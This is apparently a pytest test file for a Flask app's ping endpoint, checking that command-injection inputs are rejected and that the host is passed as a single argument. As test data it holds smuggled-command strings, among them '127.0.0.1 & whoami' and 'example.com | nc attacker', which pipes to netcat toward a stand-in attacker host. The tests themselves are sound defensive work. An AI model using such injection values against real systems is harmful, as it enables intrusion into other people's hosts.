import subprocess

import pytest

from src.app import app
from src.network_utils import ping_host


def test_should_reject_command_with_semicolon():
    with pytest.raises(ValueError):
        ping_host("127.0.0.1; echo INJECTED")


def test_should_reject_command_with_ampersand():
    with pytest.raises(ValueError):
        ping_host("127.0.0.1 & whoami")


def test_should_reject_command_with_pipe():
    with pytest.raises(ValueError):
        ping_host("example.com | nc attacker")


def test_should_only_ping_no_extra_commands(monkeypatch):
    captured = {}

    def fake_run(cmd, capture_output, text, shell, timeout):
        captured['cmd'] = cmd
        return subprocess.CompletedProcess(cmd, 0, stdout="OK", stderr="")

    monkeypatch.setattr(subprocess, "run", fake_run)

    res = ping_host("example.com", count=1)
    assert res["returncode"] == 0
    # Ensure host is passed as a single argument and no shell string was used
    assert captured['cmd'][-1] == "example.com"


def test_api_should_validate_input(monkeypatch):
    # Setup fake run to avoid actual pinging
    def fake_run(cmd, capture_output, text, shell, timeout):
        return subprocess.CompletedProcess(cmd, 0, stdout="PING OK", stderr="")

    monkeypatch.setattr(subprocess, "run", fake_run)
    client = app.test_client()

    # Valid request
    r = client.get("/api/ping?host=127.0.0.1&count=1")
    assert r.status_code == 200

    # Malicious request should be rejected (decoded by Flask)
    r2 = client.get("/api/ping?host=127.0.0.1%26echo%20INJECTED")
    assert r2.status_code == 400
